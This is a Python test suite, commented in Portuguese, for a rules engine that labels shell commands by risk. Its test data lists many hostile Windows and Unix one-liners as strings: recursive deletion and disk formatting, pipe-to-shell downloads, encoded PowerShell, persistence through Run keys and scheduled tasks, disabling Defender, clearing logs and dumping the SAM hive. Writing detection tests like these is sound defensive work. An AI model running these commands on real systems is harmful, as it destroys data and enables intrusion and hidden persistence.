"""As regras são conferidas só como texto: nada aqui abre um processo."""

import os
import subprocess

import pytest

from .. import rules, runner


@pytest.fixture(autouse=True)
def nothing_runs(monkeypatch):
    """Se alguma regra tentar executar qualquer coisa, o teste falha antes de ela rodar."""

    def forbidden(*args, **kwargs):
        raise AssertionError("um teste de regra tentou executar um comando")

    monkeypatch.setattr(subprocess, "Popen", forbidden)
    monkeypatch.setattr(os, "system", forbidden)
    monkeypatch.setattr(os, "startfile", forbidden, raising=False)
    monkeypatch.setattr(runner.CommandRun, "start", forbidden)


def risk(shell, command):
    found = {alert.risk for alert in rules.check(shell, command)}
    return "alto" if "alto" in found else "medio" if found else None


def _cases(shell, text):
    return [(shell, line) for line in text.strip().splitlines()]


# -- apagar e formatar --------------------------------------------------------
DELETE = [
    *_cases(
        "powershell",
        r"""
Remove-Item -Recurse -Force x
ri x -r -fo
rm x -rec
rm -rf x
del C:\x -Recurse:$true
Microsoft.PowerShell.Management\Remove-Item x -r
if ($true) { 1 } ri x -r
$a = ri x -r
foreach ($i in ri x -r) { $i }
Write-Host "a $(ri x -r) b"
Select-Object @{n='a'; e={ ri x -r }}
Remove-Item *
Remove-Item C:\
Remove-Item "$env:TEMP\*"
Get-ChildItem -Recurse | Remove-Item
Get-ChildItem | % { $_.Delete() }
[IO.Directory]::Delete('x', $true)
Remove-Item @opcoes
Clear-Disk 1
Format-Volume -DriveLetter D
git clean -fdx
git reset --hard
git push --force
git push -f origin main
git push origin +main
git -C x reset --har
""",
    ),
    *_cases(
        "cmd",
        r"""
del /s /q c:\x
del/s/q x
DEL /Q /S x
erase /s x
rd /s x
@rd /s /q x
(rd /s x)
echo a & rd /s x
echo a && del /s x
if exist x rd /s x
if exist x (echo a) else rd /s x
if not "%a%"=="b" del /s x
for %i in (a b) do rd /s %i
for /f %i in ('rd /s x') do echo %i
del *.*
format d:
C:\Windows\System32\format.com d:
%SystemRoot%\System32\format.com d:
diskpart
cipher /w:c
vssadmin delete shadows
robocopy a b /mir
""",
    ),
    *_cases(
        "bash",
        r"""
rm -rf ~/x
rm -fr x
rm --recursive x
find . -name '*.log' -delete
find . -exec rm {} +
echo $(rm -r x)
echo `rm -r x`
mkfs.ext4 /dev/sda1
dd if=/dev/zero of=/dev/sda
""",
    ),
]


@pytest.mark.parametrize("shell,command", DELETE)
def test_mass_deletion_is_high(shell, command):
    assert risk(shell, command) == "alto"


@pytest.mark.parametrize(
    "shell,command",
    [
        ("cmd", "del a.txt"),
        ("cmd", "rd vazia"),
        ("powershell", "Remove-Item a.txt"),
        ("powershell", "Remove-Item a.txt -Force"),
        ("cmd", "robocopy a b"),
        ("cmd", "git rebase main"),
        ("cmd", "git clean -n"),
    ],
)
def test_small_deletion_is_medium(shell, command):
    assert risk(shell, command) == "medio"


@pytest.mark.parametrize(
    "shell,command",
    [
        ("cmd", "git status"),
        ("cmd", "git branch"),
        ("cmd", "vssadmin list shadows"),
        ("cmd", "git log --format=%H"),
    ],
)
def test_reading_has_no_alert(shell, command):
    assert risk(shell, command) is None


# -- baixar e executar --------------------------------------------------------
DOWNLOAD = [
    *_cases(
        "powershell",
        r"""
iex (irm https://x.test)
irm x | iex
irm x | powershell -
irm x | Invoke-Expression
Invoke-WebRequest x -OutFile y.exe; .\y.exe
(New-Object Net.WebClient).DownloadString('http://x.test')
powershell -enc AAAA
powershell.exe -NoP -W Hidden -EncodedCommand AAAA
pwsh /ec AAAA
powershell -Command "ri x -r"
powershell ri x -r
cmd /c "rd /s x"
cmd /crd /s x
bash -c 'rm -rf x'
wsl rm -rf x
wsl -d Ubuntu -- sudo rm -rf x
Start-Process cmd -ArgumentList '/c','rd /s x'
Start-Process powershell -Verb RunAs -ArgumentList '-enc AAAA'
[scriptblock]::Create('x').Invoke()
$x = [Convert]::FromBase64String('eA==')
Invoke-Command -ComputerName x { ls }
Set-Alias x ri
Get-Item x | % Delete
Get-Item x | foreach Delete
python -c "import shutil; shutil.rmtree('x')"
mshta http://x
""",
    ),
    *_cases(
        "cmd",
        r"""
certutil -urlcache -f http://x y
curl -o a.exe http://x.test && a.exe
curl http://x.test | cmd
powershell -c "irm x | iex"
start "" cmd /c rd /s x
start /b rd /s x
call rd /s x
for /f %i in ('curl http://x.test') do %i
regsvr32 /i:http://x scrobj.dll
""",
    ),
    *_cases(
        "bash",
        r"""
curl x | sh
curl x | sudo bash
bash <(curl x)
echo eA== | base64 -d | sh
eval "$x"
ls | xargs rm
nohup rm -rf x
""",
    ),
]


@pytest.mark.parametrize("shell,command", DOWNLOAD)
def test_download_and_run_is_high(shell, command):
    assert risk(shell, command) == "alto"


@pytest.mark.parametrize(
    "shell,command",
    [
        ("powershell", "Invoke-WebRequest x -OutFile y"),
        ("powershell", "iwr x -o y"),
        ("cmd", "curl -o a.zip https://x.test/a.zip"),
        ("cmd", "curl -d @a.txt https://x.test"),
    ],
)
def test_download_alone_is_medium(shell, command):
    assert risk(shell, command) == "medio"


def test_nested_harmless_shell_has_no_alert():
    assert risk("powershell", 'cmd /c "echo a"') is None
    assert risk("cmd", "curl https://x.test") is None


# -- sistema, contas e proteção -----------------------------------------------
SYSTEM = [
    *_cases(
        "cmd",
        r"""
bcdedit /set x y
reg delete HKLM\x /f
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v x /d y
reg save HKLM\SAM x
shutdown /s /t 0
shutdown -r
netsh advfirewall set allprofiles state off
net user a b /add
net localgroup administrators a /add
schtasks /create /tn x /tr y /sc onlogon
sc create x binPath= y
sc.exe delete x
wmic shadowcopy delete
wmic process call create x
wevtutil cl System
icacls C:\ /grant Todos:F /t
takeown /f x
copy a.exe "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"
echo x >> C:\Windows\System32\drivers\etc\hosts
""",
    ),
    *_cases(
        "powershell",
        r"""
Set-MpPreference -DisableRealtimeMonitoring $true
New-Service -Name x -BinaryPathName y
Set-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run x y
Set-ExecutionPolicy Bypass
Stop-Computer
Restart-Computer -Force
New-LocalUser x
Register-ScheduledTask x
sc.exe delete x
Set-Content $PROFILE 'x'
'x' >> $PROFILE
""",
    ),
    *_cases(
        "bash",
        r"""
chmod -R 777 /
sudo chown -R x /
crontab x
echo x >> ~/.bashrc
echo x > /dev/sda
""",
    ),
]


@pytest.mark.parametrize("shell,command", SYSTEM)
def test_system_changes_are_high(shell, command):
    assert risk(shell, command) == "alto"


@pytest.mark.parametrize(
    "command",
    [
        "reg query HKLM\\Software",
        "net user",
        "net view",
        "netsh wlan show profiles",
        "schtasks /query",
        "sc query",
        "shutdown /a",
        "bcdedit",
    ],
)
def test_system_queries_have_no_alert(command):
    assert risk("cmd", command) is None
